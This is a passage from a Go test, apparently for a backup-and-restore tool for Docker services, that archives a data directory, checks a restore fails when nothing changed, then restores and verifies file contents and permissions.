	if _, err := util.RunCmd("tar", "czf", payload, "-C", s.path("data"), "."); err != nil {
		t.Fatal(err)
	}
	s.pack(t, Manifest{Services: []ServiceInfo{{Name: "s", Mounts: []Mount{bind(s.path("data"), "/data")}}}})
	repack(0o755)
	writeFile(t, s.path("data/app.db-wal"), "log")

	if err := changeMeanwhile(t, s, func() {}); err == nil || !strings.Contains(err.Error(), "nothing was changed") {
		t.Errorf("err = %v", err)
	}
	wantContents(t, s.path("data"), "app.db-wal=log app.db=old")
	wantNothingLeft(t, s.dir)

	useDocker(t)
	if _, err := s.restore(); err != nil {
		t.Fatal(err)
	}
	info, err := os.Stat(s.path("data"))
	if err != nil || (runtime.GOOS != "windows" && info.Mode().Perm() != 0o555) {
		t.Errorf("%v, %v", info.Mode(), err)
	}
	wantContents(t, s.path("data"), "app.db=old")
	repack(0o755)
	wantNothingLeft(t, s.dir)
}
